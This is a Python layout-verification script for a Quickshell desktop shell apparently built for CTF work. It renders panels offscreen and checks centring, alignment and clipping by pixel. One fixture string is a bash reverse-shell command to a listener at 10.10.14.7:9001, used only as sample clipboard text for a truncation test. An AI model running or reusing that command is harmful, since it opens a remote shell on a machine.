#!/usr/bin/env python3
"""Labels, icons and keycaps in the middle of their boxes, rows on two lines.

    python3 verify/centred.py middle   what a button, chip, stamp, keycap or
                                       tile holds has the same room on opposite
                                       sides; capitals stand at mid-height
    python3 verify/centred.py lines    a full row of a panel begins on its left
                                       line and ends on its right one, a gutter
                                       between its boxes; keycaps of as many
                                       letters are as wide; on the desk the name,
                                       the case file and the clock share a middle
    python3 verify/centred.py sharp    a frame stands on whole pixels, and its
                                       corners are closed
    python3 verify/centred.py whole    nothing is cut, over another thing or out
                                       of its panel; every panel has its full
                                       size on a screen of 1280x720, the looks
                                       panel on one of 1024x600; a message stands
                                       clear of the desk's card on five screens,
                                       and while a panel is open in that one's
                                       title bar and nowhere else;
                                       the bar holds together on five screens, and
                                       with little room its box gives up its parts
                                       in their order
    python3 verify/centred.py still    typing in the launcher, a flag taken or an
                                       error, which the panel says in words of its
                                       own, does not move the panel; the bar and
                                       the desk's card, after 160 states one after
                                       the other, look like new ones in each
    python3 verify/centred.py          all five
    python3 verify/centred.py FOLDER   the same, and the pictures stay there

Quickshell draws the shell's parts, its panels, the bar, the desk's card, the
messages, a notice and the lock (verify/scene.qml) in a home made for it, without
a screen, in both themes. The pictures are measured by the ink that is seen. A
lock is a session's own: what it shows is drawn on a plain rectangle here. Needs
qs (Quickshell). Standard library only."""
import collections, json, math, os, re, shutil, signal, subprocess, sys, tempfile, types
from multiprocessing import Pool

REPO = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
PAD, RULE, GUTTER, SHADOW = 20, 3, 16, 6
HELD = {"Btn", "Tool", "Toggle", "Choice", "Stamp", "Tag", "BarChip", "TargetChip", "Lhost", "Tile", "Message"}    # what stands in the middle of its box
CHIPS = {"BarChip", "TargetChip", "Lhost"}
BAR = 48
WALLS = ["bone-skull", "blackbird", "duel", "enso", "halftone-sun", "jolly-roger", "kanbara-snow", "lake-suwa", "red-sky", "samurai-cliff", "sunset-peaks"]
PARTS = ("middle", "lines", "sharp", "whole", "still")
# What the title bar of a panel says: a sign, what changed, and how it stands.
SAID = {"target-says-volume": ["volume-1", "VOLUME", " 65%"], "target-says-copied": ["clipboard-copy", "copied · RHOST", "2001:db8:1234:5678:9abc:def0:1234:5678"],
        "launcher-says-copied": ["clipboard-copy", "copied · SCREENSHOT", "~/ctf/inkblot/shots/20261226-151300.png"],
        "launcher-says-long": ["clipboard-copy", "copied · COMMAND FOR THE LISTENER", "bash -i >& /dev/tcp/10.10.14.7/9001 0>&1"],
        "launcher-says-notice": ["bell", "nmap", "Scan finished: 3 open ports on 10.10.11.42"], "target-says-notice": ["bell", "nmap", "Scan finished"],
        "looks-says-volume": ["volume-x", "MUTED", "100%"], "keys-says-theme": ["sun", "theme", "LIGHT"], "power-says-mic": ["mic-off", "microphone", "MUTED"]}
faults, counts = [], collections.Counter()


def fail(part, where, what):
    faults.append((part, "%s: %s" % (where, what)))


def draw(theme, out, inside):
    """The scene in one theme: a picture and a list for each step. Or live, going from state to state."""
    with tempfile.TemporaryDirectory(prefix="scene.", dir=inside) as top:
        home, data, run, stubs = (os.path.join(top, d) for d in ("home", "home/.local/share", "run", "bin"))
        kept = os.path.join(data, "risograph")
        for d in (kept + "/sway", kept + "/bin", data + "/fonts", data + "/applications", home + "/.config", home + "/.local/state", stubs):
            os.makedirs(d)
        os.mkdir(run, 0o700)
        shutil.copytree(os.path.join(REPO, "shell"), top + "/shell")
        # The lock's screen belongs to a session: here it is a rectangle, and nothing else in it is changed.
        with open(top + "/shell/lock/LockSurface.qml", encoding="utf-8") as f:
            surface = f.read()
        with open(top + "/shell/lock/LockSurface.qml", "w", encoding="utf-8") as f:
            f.write(surface.replace("\nWlSessionLockSurface {", "\nRectangle {"))
        shutil.copy(os.path.join(REPO, "verify", "scene.qml"), top + "/shell/shell.qml")
        shutil.copytree(os.path.join(REPO, "themes"), kept + "/themes")
        shutil.copy(os.path.join(REPO, "sway", "keys.conf"), kept + "/sway")
        os.symlink(os.path.join(REPO, "fonts"), data + "/fonts/risograph")
        for name in ("Foot", "Firefox", "Burp Suite"):
            with open("%s/applications/%s.desktop" % (data, name.split()[0].lower()), "w") as f:
                f.write("[Desktop Entry]\nType=Application\nName=%s\nGenericName=An app\nExec=true\n" % name)
        with open(top + "/grey.ppm", "wb") as f:
            f.write(b"P6\n2 2\n255\n" + b"\x60" * 12)
        # Nothing the shell may call reaches this machine: riso only names
        # the wallpapers, and the rest does nothing.
        script = "#!/bin/sh\n[ \"$1 $2\" = 'wall names' ] || exit 0\nprintf '%s\\n' " + " ".join("'%s\t%s/grey.ppm'" % (w, top) for w in WALLS) + "\n"
        address = "#!/bin/sh\n[ \"$1\" != -o ] || echo '3: tun0    inet 10.10.14.7/23 scope global tun0'\n"
        for path, text in ((kept + "/bin/riso", script), (stubs + "/ip", address), (stubs + "/systemctl", "#!/bin/sh\n")):
            with open(path, "w") as f:
                f.write(text)
            os.chmod(path, 0o755)
        env = {"PATH": stubs + ":/usr/local/bin:/usr/bin:/bin", "HOME": home, "XDG_RUNTIME_DIR": run, "XDG_CACHE_HOME": top + "/cache",
               "XDG_CONFIG_HOME": home + "/.config", "XDG_DATA_HOME": data, "XDG_DATA_DIRS": data, "XDG_STATE_HOME": home + "/.local/state",
               "LANG": "C.UTF-8", "QT_QPA_PLATFORM": "offscreen", "QT_QUICK_BACKEND": "software", "SCENE_OUT": out, "SCENE_THEME": theme.replace("live", "dark"), "SCENE_LIVE": "1" if theme == "live" else "", "SCENE_GREY": top + "/grey.ppm"}
        p = subprocess.run(["qs", "-p", top + "/shell"], env=env, stdin=subprocess.DEVNULL, stdout=subprocess.PIPE, stderr=subprocess.STDOUT, timeout=120)
    log = p.stdout.decode(errors="replace")
    if p.returncode or "ERROR" in log:
        fail("", theme, "the scene did not draw\n" + "\n".join("      " + line for line in log.split("\n") if "ERROR" in line or "SCENE" in line))
    return log


class Picture:
    def __init__(self, path):
        with open(path, "rb") as f:
            assert f.readline() == b"P6\n"
            self.w, self.h = map(int, f.readline().split())
            f.readline()
            self.data = f.read()

    def at(self, x, y):
        return self.data[3 * (y * self.w + x):3 * (y * self.w + x) + 3]

    def lowest(self):
        """Where what is drawn ends, from the top."""
        row = self.data[:3 * self.w]
        return next(y + 1 for y in range(self.h - 1, -1, -1) if self.data[3 * self.w * y:3 * self.w * (y + 1)] != row)

    def ink(self, x0, y0, x1, y1, corner=0):
        """Where the ink in a box begins and ends, to a part of a pixel: what
        is not the colour most of it has. The corners belong to the frame."""
        x0, y0, x1, y1 = max(0, round(x0)), max(0, round(y0)), min(self.w, round(x1)), min(self.h, round(y1))
        if x1 - x0 < 3 or y1 - y0 < 3:
            return None
        rows = [self.data[3 * (y * self.w + x0):3 * (y * self.w + x1)] for y in range(y0, y1)]
        wide, high = x1 - x0, y1 - y0
        ground = collections.Counter(row[i:i + 3] for row in rows for i in range(0, 3 * wide, 3)).most_common(1)[0][0]
        g0, g1, g2 = ground
        cols, lines, most = [0] * wide, [0] * high, 0
        for y, row in enumerate(rows):
            if row == ground * wide:
                continue
            edge = corner if y < corner or y >= high - corner else 0
            for x in range(edge, wide - edge):
                i = 3 * x
                d = max(abs(row[i] - g0), abs(row[i + 1] - g1), abs(row[i + 2] - g2))
                if d > cols[x]:
                    cols[x] = d
                if d > lines[y]:
                    lines[y] = d
        most = max(cols)
        if most < 24:
            return None

        def end(v):
            # A faint thing, as the star of a level, by its own strength.
            first = next(i for i, d in enumerate(v) if d > 0.1 * most)
            own = max(v[first:first + 6])
            first = next(i for i, d in enumerate(v) if d > 0.12 * own)
            return first + 1 - min(1, v[first] / (0.95 * own))

        def ends(v):
            return end(v), len(v) - end(v[::-1])
        left, right = ends(cols)
        top, bottom = ends(lines)
        return x0 + left, y0 + top, x0 + right, y0 + bottom


def within(items):
    """For each item, what is in it at any depth."""
    kids = collections.defaultdict(list)
    for it in items:
        kids[it["p"]].append(it)

    def under(i):
        for c in kids[i]:
            yield c
            yield from under(c["i"])
    return under


def middle(where, scene, picture):
    under, by = within(scene["items"]), {it["i"]: it for it in scene["items"]}

    def holder(i):
        """The box a thing stands in: a stamp's icon is the stamp's, not the chip's round it."""
        while i["p"] in by:
            i = by[i["p"]]
            if i["t"] in HELD or i["t"] == "Field":
                return i

    for it in scene["items"]:
        cap = it["t"] == "Raised" and it["p"] in by and by[it["p"]]["t"] == "Kbd"
        if it["t"] == "Raised" and it["p"] in by and by[it["p"]]["t"] == "Plate":
            # A name on its strip: sideways by what is drawn, up and down by its capitals. A tail has air under it.
            counts["boxes"] += 1
            left, top, right, bottom = it["x"] + 2, it["y"] + 2, it["x2"] - 2, it["y2"] - 2
            ink, name = picture.ink(left, top, right, bottom, 5), next(i for i in under(it["i"]) if "text" in i)
            side, up = ((ink[0] - left) - (right - ink[2])) / 2, name["base"] - name["cap"] / 2 - (top + bottom) / 2
            if abs(side) > 0.8 or abs(up) > 0.51 or bottom - ink[3] < 2:
                fail("middle", where, "the name on its strip: %.1f px off sideways, %.1f up and down, %.1f px under it" % (side, up, bottom - ink[3]))
        if it["t"] == "TermBar" and not it.get("tilt"):
            # A title bar: its words and signs on one line, through the middle over its rule.
            mid = (it["y"] + it["y2"] - 2) / 2
            for i in under(it["i"]):
                if "text" in i and i["a"] > 0.05:
                    counts["boxes"] += 1
                    ink = picture.ink(i["x"], it["y"], i["x2"], it["y2"] - 2) if "icon" in i else None
                    up = (ink[1] + ink[3]) / 2 - mid if ink else i["base"] - i["cap"] / 2 - mid
                    if abs(up) > (0.85 if ink else 0.51):
                        fail("middle", where, "%s in the title bar is %.1f px off mid-height" % (i.get("icon") or i["text"], up))
        if "box" not in it or it.get("tilt") or not (it["t"] in HELD or cap or it["t"] == "Field"):
            continue
        box, inner = it["box"], [i for i in under(it["i"])]
        texts = [i for i in inner if "text" in i and i["a"] > 0.05]
        if not texts:
            continue
        counts["boxes"] += 1
        edge, off = box["border"], box["shift"]
        x0, y0, x1, y1 = it["x"] + off + edge, it["y"] + off + edge, it["x2"] + off - edge, it["y2"] + off - edge
        name = "%s %s" % (it["t"] if not cap else "Kbd", " ".join("<%s>" % i["icon"] if "icon" in i else i["text"] for i in texts))
        # Two lines: from the capitals of the first to the line of the second.
        words = [t for t in texts if "icon" not in t]
        two = it["t"] == "Message" or it["t"] == "Btn" and len(words) == 2 and words[0]["x"] == words[1]["x"]
        for i in texts:
            # Capitals at mid-height, or half a pixel off in an odd box.
            if i["text"] == "…":
                ink = picture.ink(x0 + 1, y0 + 1, x1 - 1, y1 - 1)
                if not ink or abs((ink[1] + ink[3]) - (y0 + y1)) / 2 > 1:
                    fail("middle", where, "%s: the dots are off mid-height" % name)
            elif "icon" not in i and i["lines"] == 1 and it["t"] != "Tile" and not two and i["text"] != "★":
                off_middle = lambda t: t["base"] - t["cap"] / 2 - (y0 + y1) / 2
                up = off_middle(i)
                # Smaller type after a label stands on the label's line.
                if abs(up) > 0.51 and not any(t["base"] == i["base"] and abs(off_middle(t)) < 0.51 for t in texts if "icon" not in t):
                    fail("middle", where, "%s: the capitals of %s are %.1f px off mid-height" % (name, i["text"], up))
            elif "icon" in i and holder(i) is it:
                ink = picture.ink(i["x"], y0, i["x2"], y1)
                if ink and abs((ink[1] + ink[3]) - (y0 + y1)) / 2 > 0.85:
                    fail("middle", where, "%s: the icon is %.1f px off mid-height" % (name, ((ink[1] + ink[3]) - (y0 + y1)) / 2))
        if it["t"] == "Field":
            # Its sign, or what is typed, is as far from the left as the keycap from the right.
            key = next((by[i["p"]] for i in inner if i["t"] == "Raised" and by[i["p"]]["t"] == "Kbd"), None)
            sides = key and (min(t["x"] for t in texts) - it["x"], it["x2"] - key["x2"])
            if key and abs(sides[0] - sides[1]) > 0.51:
                fail("middle", where, "%s: %g px before the first thing in the field and %g after the keycap" % (name, *sides))
            continue
        corner = max(0, round(box["radius"]) - edge + 1) if box["radius"] else 0
        ink = picture.ink(x0, y0, x1, y1, corner)
        if not ink:
            fail("middle", where, "%s: nothing is drawn in it" % name)
            continue
        side = ((ink[0] - x0) - (x1 - ink[2])) / 2
        # A chip on the bar that ends with a word: the next pixel is no better.
        ends = max(texts, key=lambda t: t["x2"])
        if abs(side) > (0.6 if it["t"] in CHIPS and holder(ends) is it else 0.8):
            fail("middle", where, "%s: %.1f px to the %s of the middle" % (name, abs(side), "right" if side > 0 else "left"))
        up = (min(t["base"] - t["cap"] for t in words) + max(t["base"] for t in words) - y0 - y1) / 2 if words else 0
        if two and abs(up) > 0.51:
            fail("middle", where, "%s: %.1f px %s the middle" % (name, abs(up), "under" if up > 0 else "over"))


def notice(where, scene):
    """What a notice says, however little, begins and ends a pad from the strip over it and from the card's end."""
    items, card = scene["items"], scene["items"][0]
    strip = next(it for it in items if it["t"] == "Head")
    said = [it for it in items if it["y"] >= strip["y2"] and it["a"] > 0.05 and ("box" in it or it.get("text", "").strip())]
    counts["boxes"] += 1
    if not said:
        return fail("middle", where, "the notice says nothing")
    over, under = min(it["y"] for it in said) - strip["y2"], card["y2"] - card["box"]["border"] - max(it["y2"] for it in said)
    if max(abs(over - PAD), abs(under - PAD)) > 0.51:
        fail("middle", where, "%g px over what the notice says and %g under it, not %d" % (over, under, PAD))


def seen(items, by):
    """The items without what a list or a field hides: those beyond its end."""
    kept = []
    for it in items:
        p = it["p"]
        while p in by:
            c = by[p]
            if c.get("clip") and (it["y"] >= c["y2"] or it["y2"] <= c["y"] or it["x"] >= c["x2"] or it["x2"] <= c["x"]):
                break
            p = c["p"]
        else:
            kept.append(it)
    return kept


def corners(where, scene, picture):
    """In the corners of a card's coloured head there is its colour and the frame's, and nothing that is behind them."""
    for it in scene["items"]:
        if it["t"] not in ("TermBar", "Head") or it.get("tilt"):
            continue
        left, top, right = round(it["x"]), round(it["y"]), round(it["x2"])
        edge, head = picture.at(left - 1, round((it["y"] + it["y2"]) / 2)), picture.at((left + right) // 2, top)
        counts["corners"] += 2
        # On the line between the two colours: how far along, then how far off it.
        whole = sum((h - e) ** 2 for e, h in zip(edge, head))
        for x0, side in ((left, "left"), (right - 4, "right")):
            worst, tip = 0, 0
            for y in range(top, top + 4):
                for x in range(x0, x0 + 4):
                    seen_there = picture.at(x, y)
                    part = max(0, min(1, sum((p - e) * (h - e) for p, e, h in zip(seen_there, edge, head)) / whole))
                    worst = max(worst, max(abs(p - e - part * (h - e)) for p, e, h in zip(seen_there, edge, head)))
                    if (x, y) == (left if side == "left" else right - 1, top):
                        tip = part
            if worst > 6:
                fail("sharp", where, "something shines through the %s corner of a %s, %d off its colours" % (side, it["t"], worst))
            if tip > 0.5:
                fail("sharp", where, "the %s corner of a %s is square in a round frame" % (side, it["t"]))


def caps(where, scene):
    """Keycaps of one size and as many letters are as wide."""
    by, wide = {it["i"]: it for it in scene["items"]}, collections.defaultdict(set)
    for it in scene["items"]:
        # A label stands on its cap's face.
        cap = by.get(by.get(it["p"], it)["p"])
        if "text" in it and cap and cap["t"] == "Raised" and by.get(cap["p"], cap)["t"] == "Kbd":
            wide[it["size"], len(it["text"]), it["text"] == "or"].add(round(cap["x2"] - cap["x"], 2))
    for (size, letters, _), widths in wide.items():
        counts["rows"] += 1
        if len(widths) > 1:
            fail("lines", where, "keycaps of %d letters are %s px wide" % (letters, " and ".join("%g" % w for w in sorted(widths))))


def sharp(where, items):
    """A frame stands on whole pixels, or its lines blur. So does a line of text, and a part of a row, such as the three
    dots of a title bar: they would be uneven."""
    for it in items:
        # What is typed has its line on a whole pixel, not its box.
        if not it.get("tilt") and it["t"] != "QQuickTextInput" and ("text" in it or it["t"] == "QQuickRectangle"):
            counts["frames"] += 1
            if max(abs(it[v] - round(it[v])) for v in ("x", "y")) > 0.02:
                fail("sharp", where, "%s stands between two pixels, at %g, %g" % (it.get("icon") or it.get("text") or "a part %g px wide" % (it["x2"] - it["x"]), it["x"], it["y"]))
        if "box" in it and it["box"]["border"] and not it.get("tilt"):
            off = [v for v in (it["x"], it["y"], it["x2"], it["y2"]) if abs(v - round(v)) > 0.02]
            counts["frames"] += 1
            if off:
                fail("sharp", where, "a %s stands between two pixels, at %g, %g to %g, %g" % (it["t"], it["x"], it["y"], it["x2"], it["y2"]))


def lines(where, frame, inside, keycap, under):
    """Full rows: from one line of the panel to the other, a gutter apart."""
    left, right = frame["x"] + RULE + PAD, frame["x2"] - RULE - PAD
    faces = [it for it in inside if "box" in it]
    nested = {i["i"] for it in faces for i in under(it["i"])}
    rows = collections.defaultdict(list)
    for it in faces:
        if it["i"] not in nested and it["i"] not in keycap:
            rows[round(it["y"] * 2)].append(it)
    for row in rows.values():
        row.sort(key=lambda it: it["x"])
        if len(row) < 2 and row[0]["x2"] - row[0]["x"] < 0.6 * (right - left):
            continue
        counts["rows"] += 1
        if abs(row[0]["x"] - left) > 0.01 or abs(row[-1]["x2"] - right) > 0.01:
            fail("lines", where, "a row of %d goes from %g to %g, not from %g to %g" % (len(row), row[0]["x"], row[-1]["x2"], left, right))
        for a, b in zip(row, row[1:]):
            if abs(b["x"] - a["x2"] - GUTTER) > 0.01:
                fail("lines", where, "%g px between two boxes of a row, not %d" % (b["x"] - a["x2"], GUTTER))
        # As wide as each other, or on the panel's four columns.
        column = (right - left - 3 * GUTTER) / 4
        if max(it["x2"] - it["x"] for it in row) - min(it["x2"] - it["x"] for it in row) > 1.01:
            for it in row:
                if abs((it["x"] - left + column / 2) % (column + GUTTER) - column / 2) > 0.51:
                    fail("lines", where, "a box begins at %g, on none of the four columns" % it["x"])
    # What the keys do, along the foot: from one line to the other as well.
    for foot in inside:
        hints = sorted((it for it in inside if it["p"] == foot["i"]), key=lambda it: it["x"]) if foot["t"] == "Hints" else []
        if len(hints) > 1:
            counts["rows"] += 1
            if abs(hints[0]["x"] - left) > 0.01 or abs(hints[-1]["x2"] - right) > 1:
                fail("lines", where, "the keys go from %g to %g, not from %g to %g" % (hints[0]["x"], hints[-1]["x2"], left, right))


def whole(where, inside, clips, under, may=()):
    """Nothing cut but what may be, nothing over another."""
    faces = [it for it in inside if "box" in it]
    words = [it for it in inside if "text" in it and it["i"] not in clips and not it.get("tilt")]
    for it in words:
        if it.get("cut") and it["i"] not in may and "long" not in where:
            fail("whole", where, "%s is cut" % it["text"])
        if it["t"] == "QQuickTextInput" and it["end"] > it["x2"] + 0.5:
            fail("whole", where, "%s does not fit its field" % it["text"])
    spots = [(it["x"], it["base"] - it["cap"] if it["lines"] == 1 else it["y"], it.get("end", it["x2"]), it["base"] if it["lines"] == 1 else it["y2"], it) for it in words]
    for n, (ax, ay, ax2, ay2, a) in enumerate(spots):
        for bx, by, bx2, by2, b in spots[n + 1:]:
            if min(ax2, bx2) - max(ax, bx) > 0.5 and min(ay2, by2) - max(ay, by) > 0.5:
                fail("whole", where, "%s is over %s" % (a.get("icon", a["text"]), b.get("icon", b["text"])))
    for n, a in enumerate(faces):
        held = {i["i"] for i in under(a["i"])}
        for b in faces[n + 1:]:
            w, h = min(a["x2"], b["x2"]) - max(a["x"], b["x"]), min(a["y2"], b["y2"]) - max(a["y"], b["y"])
            if w > 0.5 and h > 0.5 and b["i"] not in held and a["i"] not in {i["i"] for i in under(b["i"])}:
                fail("whole", where, "two boxes are over each other")


def says(where, words):
    """A message in a panel's title bar, in place of what stands there, clear of the label. A long value gives up its
    middle, and what a notice says its end, down to the fifteen letters of an address, and only then the label its own."""
    label, sign, *_ = words
    told, (*first, value) = [t.get("icon", t["text"]) for t in words[1:]], SAID[where.split("panel-")[1]]
    head, cut, tail = told[-1].partition("…")
    if told[:-1] != first or not (told[-1] == value or cut and (tail == "") == (first[0] == "bell") and value.startswith(head) and value.endswith(tail)):
        fail("whole", where, "its title bar says %s" % " ".join(told))
    if sign["x"] - label["end"] < GUTTER - 0.6:
        fail("whole", where, "%.0f px between the label and the message" % (sign["x"] - label["end"]))
    if cut and len(told[-1]) < 15 or label.get("cut") and len(told[-1]) > 15:
        fail("whole", where, "%d letters of the value, and the label is %s" % (len(told[-1]), "cut" if label.get("cut") else "whole"))
    counts["said"] += 1
    return {label["i"]}


def panel(where, scene):
    by, under = {it["i"]: it for it in scene["items"]}, within(scene["items"])
    frame = next(it for it in scene["items"] if "box" in it and it["box"]["border"] == RULE)
    inside = seen([it for it in under(frame["i"]) if it["a"] > 0.05], by)
    clips = {i["i"] for it in inside if it.get("clip") for i in under(it["i"])}
    lines(where, frame, inside, {it["i"] for it in inside if by[it["p"]]["t"] == "Kbd"}, under)
    left, right, low = frame["x"] + RULE + PAD, frame["x2"] - RULE - PAD, frame["y2"] - RULE - PAD
    # The title bar's label, and at its end a path or a message.
    bar = next(it for it in inside if it["t"] == "TermBar")
    words = sorted((it for it in under(bar["i"]) if "text" in it and it["a"] > 0.05), key=lambda it: it["x"])
    may = says(where, words) if "-says-" in where else set()
    if len(words) > 1:
        counts["rows"] += 1
        if abs(words[-1]["end"] - right) > 1:
            fail("lines", where, "the title bar ends at %g, and the panel's line is at %g" % (words[-1]["end"], right))
    whole(where, inside, clips, under, may)
    if "launcher" in where:
        rows(where, inside, under)
    # Nothing out of the panel's lines, but for its title bar's own.
    for it in inside:
        if it["i"] in clips or not ("text" in it or "box" in it) or it["y"] <= frame["y"] + 40:
            continue
        if it["x"] < left - 0.6 or it.get("end", it["x2"]) > right + 0.6 or it["y2"] > low + 0.6:
            fail("whole", where, "%s stands out of the panel's lines" % (it.get("text") or it["t"]))
    if frame["y2"] - frame["y"] > scene["room"]:
        fail("whole", where, "%g px tall, with %g on the screen" % (frame["y2"] - frame["y"], scene["room"]))
    if frame["x2"] - frame["x"] > 1280 - 2 * GUTTER:
        fail("whole", where, "%g px wide" % (frame["x2"] - frame["x"]))


def rows(where, inside, under):
    """In the launcher the field and each row begin at one distance from their left and end at the same from their right."""
    ends = set()
    for it in inside:
        parts = list(under(it["i"]))
        if it["t"] == "Field":
            sign, key = next(i for i in parts if "icon" in i), next(i for i in parts if i["t"] == "Kbd")
            ends |= {round(sign["x"] - it["x"], 1), round(it["x2"] - key["x2"], 1)}
        elif it["t"] == "Raised" and abs(it["x2"] - it["x"] - 720) < 0.5:
            tile, kind = next(i for i in parts if "box" in i), max((i for i in parts if "text" in i), key=lambda i: i["x2"])
            ends |= {round(tile["x"] - it["x"], 1), round(it["x2"] - kind["end"])}
            counts["rows"] += 1
    if max(ends) - min(ends) > 0.51:
        fail("lines", where, "the field and the rows begin and end %s px from their sides" % " or ".join("%g" % v for v in sorted(ends)))


LOCKED = {"lock-box": "case · inkblot · 10.10.11.42", "lock-none": "type to unlock", "lock-name": "case · The-Longest-Box-Name-That-Fits32", "lock-address": "2001:db8:1234:5678:9abc:def0:1234:5678"}


def lock(where, scene, picture):
    """The lock's card: its field from line to line, every line of text in the middle by its ink, the clock at any minute,
    what is typed at the field's mid-height, and of the box as much as fits whole."""
    by, under = {it["i"]: it for it in scene["items"]}, within(scene["items"])
    card = next(it for it in scene["items"] if "box" in it and it["box"]["border"] == RULE and not it.get("tilt"))
    inside = [it for it in under(card["i"]) if it["a"] > 0.05]
    lines(where, card, inside, {it["i"] for it in inside if by[it["p"]]["t"] == "Kbd"}, under)
    whole(where, inside, set(), under)
    field = next(it for it in inside if it["t"] == "Field")
    held, key = {it["i"] for it in under(field["i"])}, next(it for it in under(field["i"]) if it["t"] == "Kbd")
    for it in inside:
        if it["t"] in ("Caret", "QQuickRectangle") and it["i"] in held and by[it["p"]]["t"] == "QQuickRow":
            counts["boxes"] += 1
            up = (it["y"] + it["y2"] - field["y"] - field["y2"]) / 2
            if abs(up) > 0.51:
                fail("middle", where, "a part of what is typed is %.1f px off the field's mid-height" % up)
            if it["x2"] > key["x"] - 8:
                fail("whole", where, "what is typed ends %g px before the keycap" % (key["x"] - it["x2"]))
        if "text" not in it or it.get("tilt") or it["i"] in held or it["y"] < card["y"] + 40:
            continue
        counts["boxes"] += 1
        ink = picture.ink(card["x"] + RULE, it["y"], card["x2"] - RULE, it["y2"])
        side = (ink[0] + ink[2] - card["x"] - card["x2"]) / 2
        if abs(side) > 0.8:
            fail("middle", where, "%s is %.1f px to the %s of the middle" % (it["text"], abs(side), "right" if side > 0 else "left"))
    word = LOCKED.get(where.split()[1])
    if word and word not in [it.get("text") for it in inside]:
        fail("whole", where, "it does not say %s" % word)


def sheet(where, scene):
    """The groups of keys over their three columns: moving one from the longest to the shortest would not even them out,
    what the three at the top hold stands on the same lines, and one line is as far from the next in every group. A caption
    stands on the line of the group's name and ends where the keys end."""
    by, under = {it["i"]: it for it in scene["items"]}, within(scene["items"])
    frame = next(it for it in scene["items"] if "box" in it and it["box"]["border"] == RULE)
    columns, top, steps = {}, {}, set()
    for it in seen(under(frame["i"]), by):
        if it["t"] == "Raised" and it["x2"] - it["x"] > 300:
            columns.setdefault(it["x"], []).append(it["y2"] - it["y"])
            if it["x"] not in top or it["y"] < top[it["x"]]["y"]:
                top[it["x"]] = it
            # As much room over each line's capitals, after one that wraps too.
            keys = {k["p"]: k for k in under(it["i"]) if k["t"] == "Kbd"}
            rows = sorted(((t, keys[t["p"]]) for t in under(it["i"]) if "text" in t and t["p"] in keys), key=lambda r: r[0]["y"])
            over = [b["y"] - max(k["y2"], a["y2"] + (k["y2"] - k["y"] - a["base"] + a["y"]) / 2) for (a, k), (b, _) in zip(rows, rows[1:])]
            counts["rows"] += len(over)
            steps.update(over)
            first, *more = sorted((t for t in under(it["i"]) if t["t"] == "Meta" and "base" in t), key=lambda t: t["x"])
            for caption in more:
                counts["rows"] += 1
                if caption["base"] != first["base"] or abs(it["x2"] - caption["x2"] - PAD - 2) > 0.5 or caption["x"] - first["x2"] < GUTTER - 1:
                    fail("lines", where, "%s ends at %g and begins %g px after %s" % (caption["text"], caption["x2"], caption["x"] - first["x2"], first["text"]))
    if max(steps) - min(steps) > 0.6:
        fail("lines", where, "from %g px to %g px over the lines of the groups" % (min(steps), max(steps)))
    tall = lambda groups: sum(groups) + GUTTER * (len(groups) - 1)
    longest, shortest = max(columns.values(), key=tall), min(columns.values(), key=tall)
    counts["rows"] += 1
    if len(columns) != 3 or tall(shortest) + GUTTER + min(longest) < tall(longest) - 0.5:
        fail("lines", where, "%d columns, %g px to %g px tall" % (len(columns), tall(shortest), tall(longest)))
    # What little a column is shorter is given to it. A line that wraps is not known before.
    for column in columns.values() if "long" not in where else ():
        if 0.5 < tall(longest) - tall(column) <= 8 * len(column):
            fail("lines", where, "a column ends %g px over the longest" % (tall(longest) - tall(column)))
    beside = [sorted(i["base"] for i in under(it["i"]) if "text" in i and i["x"] - x < PAD + RULE) for x, it in top.items()]
    for n, across in enumerate(zip(*beside)):
        counts["rows"] += 1
        if max(across) - min(across) > 0.5:
            fail("lines", where, "line %d of the groups at the top is %g px higher in one than in another" % (n, max(across) - min(across)))


def card(where, scene):
    """On the desk: the name, the case file with its clock, and the stamps."""
    boxes = [it for it in scene["items"] if "box" in it]
    under = within(scene["items"])
    nested = {i["i"] for it in boxes for i in under(it["i"])}
    faces = sorted((it for it in boxes if it["i"] not in nested), key=lambda it: it["y"])
    small = [it for it in faces if it["t"] in ("Tag", "Stamp")]
    rest = [it for it in faces if it not in small]
    if "none" in where:
        # The name and its tile, then the card under them: as wide, unless the name is a short one, and then in its middle.
        start = max(rest, key=lambda it: it["y"])
        first, last = min(it["x"] for it in rest if it is not start), max(it["x2"] for it in rest if it is not start)
        apart_by = max(abs(first - start["x"]), abs(last - start["x2"])) if "short" not in where else abs(first + last - start["x"] - start["x2"]) / 2
        if apart_by > 0.51:
            fail("lines", where, "the name goes from %g to %g, the card under it from %g to %g" % (first, last, start["x"], start["x2"]))
        # What to do at the left, the keys at the right, as far from the yellow rule as from the frame.
        inside = list(under(start["i"]))
        words, keys = [it for it in inside if "text" in it and it["size"] == max(i["size"] for i in inside if "text" in i)], [it for it in inside if it["t"] == "Kbd"]
        counts["rows"] += len(keys)
        lefts, rights = {it["x"] - start["x"] - 6 for it in words}, {start["x2"] - 2 - it["x2"] for it in keys}
        if len(words) != len(keys) or max(lefts | rights) - min(lefts | rights) > 0.51:
            fail("lines", where, "the lines begin %s px in and end %s px in" % (" or ".join("%g" % v for v in sorted(lefts)), " or ".join("%g" % v for v in sorted(rights))))
        return
    name, lower = rest[0], rest[1:]
    at = (name["x"] + name["x2"]) / 2
    for what, group in (("the case file and its clock", lower), ("the stamps", small)):
        if group:
            mid = (min(it["x"] for it in group) + max(it["x2"] for it in group)) / 2
            if abs(mid - at) > 1:
                fail("lines", where, "the middle of %s is %.1f px off the name's" % (what, mid - at))
    # However long the name, the card is one block, and an address is whole.
    wide, below = name["x2"] - name["x"], max(it["x2"] for it in lower) - min(it["x"] for it in lower)
    if wide > below + 1 or "long" in where and wide < 0.95 * below:
        fail("whole", where, "the name takes %d px, what stands under it %d" % (wide, below))
    for it in scene["items"]:
        if it.get("cut"):
            fail("whole", where, "%s is cut" % it["text"])
    # The clock begins where the turned case file's right corner is.
    file, *clock = sorted(lower, key=lambda it: it["x"])
    corner = file["y"] + (file["x2"] - file["x"]) / 2 * math.sin(math.radians(1.4))
    if len({round(it["x2"] - it["x"]) for it in clock}) > 1:
        fail("lines", where, "the hours take %d px and the minutes %d" % tuple(it["x2"] - it["x"] for it in sorted(clock, key=lambda it: it["y"])))
    if clock and abs(min(it["y"] for it in clock) - corner) > 1:
        fail("lines", where, "the clock begins %.1f px off the case file's corner" % (min(it["y"] for it in clock) - corner))


def apart(theme, scenes, lowest):
    """On each screen a message stands clear of the desk's card, as drawn, and of the screen's end."""
    messages = [s for name, s in scenes.items() if name.startswith("message-") and name != "message-behind"]
    for name, scene in scenes.items():
        if not name.startswith("card-"):
            continue
        tall = scene["screen"]
        end = BAR + (tall - BAR - scene["high"]) / 2 + lowest[name]
        for message in messages:
            lift = dict(message["lifts"])[tall]
